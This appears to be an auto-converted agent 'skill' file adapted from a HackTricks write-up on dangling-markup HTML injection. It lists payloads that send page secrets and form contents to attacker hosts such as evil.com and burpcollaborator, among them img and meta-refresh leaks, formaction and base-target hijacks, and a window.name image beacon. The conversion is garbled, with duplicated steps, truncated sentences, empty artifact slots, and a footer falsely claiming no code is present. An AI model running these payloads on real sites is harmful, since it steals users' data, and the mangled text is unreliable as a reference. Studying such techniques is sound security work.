---
id: challenge-dangling-markup-html-scriptless-injection-b249b5
name: Dangling Markup - HTML scriptless injection
description: This technique can be use to extract information from a user when an HTML injection is found. This is very useful if you don't find any way to exploit a XSS but you can inject some HTML tags.\ It is also useful if some secret is saved in clear text in the HTML and you want to exfiltrate it from the client, or if you want to mislead some script execution. Several techniques commented here can be used to bypass some Content Security Policy by exfiltrating information in unexpected ways (html tags, CSS, http-meta tags, forms, base...).
category: web
triggers: [dangling markup - html scriptless injection, xss, unknown, dangling, markup, html, scriptless, injection]
tools: []
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: shishirsub10-hacktricks-a328e954d897
source_type: challenge
version: 1.0.0
level: advanced
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Dangling Markup - HTML scriptless injection

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `shishirsub10-hacktricks-a328e954d897.json` (`TECH-60FBBD10565D79A6`)
**Source validation:** `imported`

## When to use

- Dangling Markup - HTML scriptless injection
- xss
- Unknown

## Steps

### 1. Stealing clear text secrets

If you inject <img src='http://evil.com/log.cgi? when the page is loaded the victim will send you all the code between the injected img tag and the next quote inside the code. If a secret is somehow located in that chunk, you will steal i t(you can do the same thing using a double quote,take a look which could be more interesting to use). If the img tag is forbidden (due to CSP for example) you can also use <meta http-equiv="refresh" content="4; URL='http://evil.com/log.cgi? Note that Chrome blo Documented artifact: <img src='http://attacker.com/log.php?HTML= <meta http-equiv="refresh" content='0; url=http://evil.com/log.php?text= <meta http-equiv="refresh" content='0;URL=ftp://evil.com?a=

### 2. Stealing clear text secrets (command 2)

If you inject @import//hackvertor.co.uk? steal me!;

### 3. Stealing clear text secrets (command 3)

If you inject <img src='http://evil.com/log.cgi? when the page is loaded the victim will send you all the code between the injected img tag and the next quote inside the code. If a secret is somehow located in that chunk, you will steal i t(you can do the same thing using a double quote,take a look which could be more interesting to use). If the img tag is forbidden (due to CSP for example) you can also use <meta http-equiv="refresh" content="4; URL='http://evil.com/log.cgi? Note that Chrome blo Documented artifact: <table background='//your-collaborator-id.burpcollaborator.net?'

### 4. Stealing forms

Then, the forms that send data to path (like ) will send the data to the malicious domain. Documented artifact:

### 5. Stealing forms 3

The button can change the URL where the information of the form is going to be sent with the attribute "formaction": An attacker can use this to steal the information. Find an example of this attack in this writeup. Documented artifact: I get consumed!

### 6. Stealing clear text secrets 2

Using the latest mentioned technique to steal forms (injecting a new form header) you can then inject a new input field: and this input field will contain all the content between its double quote and the next double quote in the HTML. This attack mix the "_Stealing clear text secrets_" with "_Stealing forms2_". You can do the same thing injecting a form and an tag. All the data until a closed is found will be sent: Documented artifact: <input type='hidden' name='review_body' value="

### 7. Stealing clear text secrets 2 (command 2)

Using the latest mentioned technique to steal forms (injecting a new form header) you can then inject a new input field: and this input field will contain all the content between its double quote and the next double quote in the HTML. This attack mix the "_Stealing clear text secrets_" with "_Stealing forms2_". You can do the same thing injecting a form and an tag. All the data until a closed is found will be sent: Documented artifact: Click Me<option

### 8. Form parameter injection

You can change the path of a form and insert new values so an unexpected action will be performed: Documented artifact: ← Injected lines ← Existing form (ignored by the parser) ... ← Subverted field ... ...

### 9. Stealing clear text secrets via noscript

Is a tag whose content will be interpreted if the browser doesn't support javascript (you can enable/disable Javascript in Chrome in chrome://settings/content/javascript). A way to exfiltrate the content of the web page from the point of injection to the bottom to an attacker controlled site will be injecting this: Documented artifact:

### 10. Bypassing CSP with user interaction

From this portswiggers research you can learn that even from the most CSP restricted environments you can still exfiltrate data with some user interaction. In this occasion we are going to use the payload: Note that you will ask the victim to click on a link that will redirect him to payload controlled by you. Also note that the target attribute inside the base tag will contain HTML content until the next single quote.\ This will make that the value of window.name if the link is clicked is going Documented artifact: You must click me <base target='

### 11. Bypassing CSP with user interaction (command 2)

From this portswiggers research you can learn that even from the most CSP restricted environments you can still exfiltrate data with some user interaction. In this occasion we are going to use the payload: Note that you will ask the victim to click on a link that will redirect him to payload controlled by you. Also note that the target attribute inside the base tag will contain HTML content until the next single quote.\ This will make that the value of window.name if the link is clicked is going Documented artifact: if(window.name) { new Image().src='//your-collaborator-id.burpcollaborator.net?'+encodeURIComponent(window.name);

### 12. Misleading script workflow 1 - HTML namespace attack

Insert a new tag with and id inside the HTML that will overwrite the next one and with a value that will affect the flow of a script. In this example you are selecting with whom a information is going to be shared: Documented artifact: ← Injected markup ... Share this status update with: ← Legitimate optional element of a dialog ... function submit_status_update() { ... request.share_with = document.getElementById('share_with').value; ... }

_No executable command or code block was present in the source._

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
